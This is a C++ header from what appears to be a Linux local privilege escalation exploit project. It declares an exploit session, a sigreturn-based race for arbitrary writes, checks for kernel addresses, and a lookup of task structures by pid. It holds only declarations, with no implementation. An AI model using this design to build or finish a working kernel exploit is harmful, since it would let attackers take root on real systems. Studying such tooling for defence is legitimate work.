#ifndef LSPRIVILEGE_ROUTE_API_HPP
#define LSPRIVILEGE_ROUTE_API_HPP

#include <array>
#include <cstdint>
#include "support/status.hpp"

#include "memory/payload_builder.h"

namespace lsprivilege::session {
    struct ExploitSession;
} // namespace lsprivilege::session

namespace lsprivilege::route {
    void reserve_standard_io(void);

    /* Read-only view of the process-global stdio backups taken by
     * reserve_standard_io(); the sigreturn waiter thread restores fds 0..2. */
    [[nodiscard]] const std::array<int32_t, 3> &standard_io_backup_snapshot(void);

    /* Backend-directed race for the sigreturn middleware. */
    Status sigreturn_attack_write(lsprivilege::session::ExploitSession &session,
                                  const lsprivilege::memory::WriteRequest &request);

    /* Runtime image address of a profile-relative offset, and the kernel
     * address predicate used by the sigreturn stage guards. */
    [[nodiscard]] uintptr_t sigreturn_image_address(uint64_t image_offset);

    [[nodiscard]] bool sigreturn_is_kernel_address(uintptr_t value);

    /* Find a task by pid through the open channel (init_task.tasks walk). */
    [[nodiscard]] uintptr_t sigreturn_find_task(pid_t pid);
} // namespace lsprivilege::route

#endif
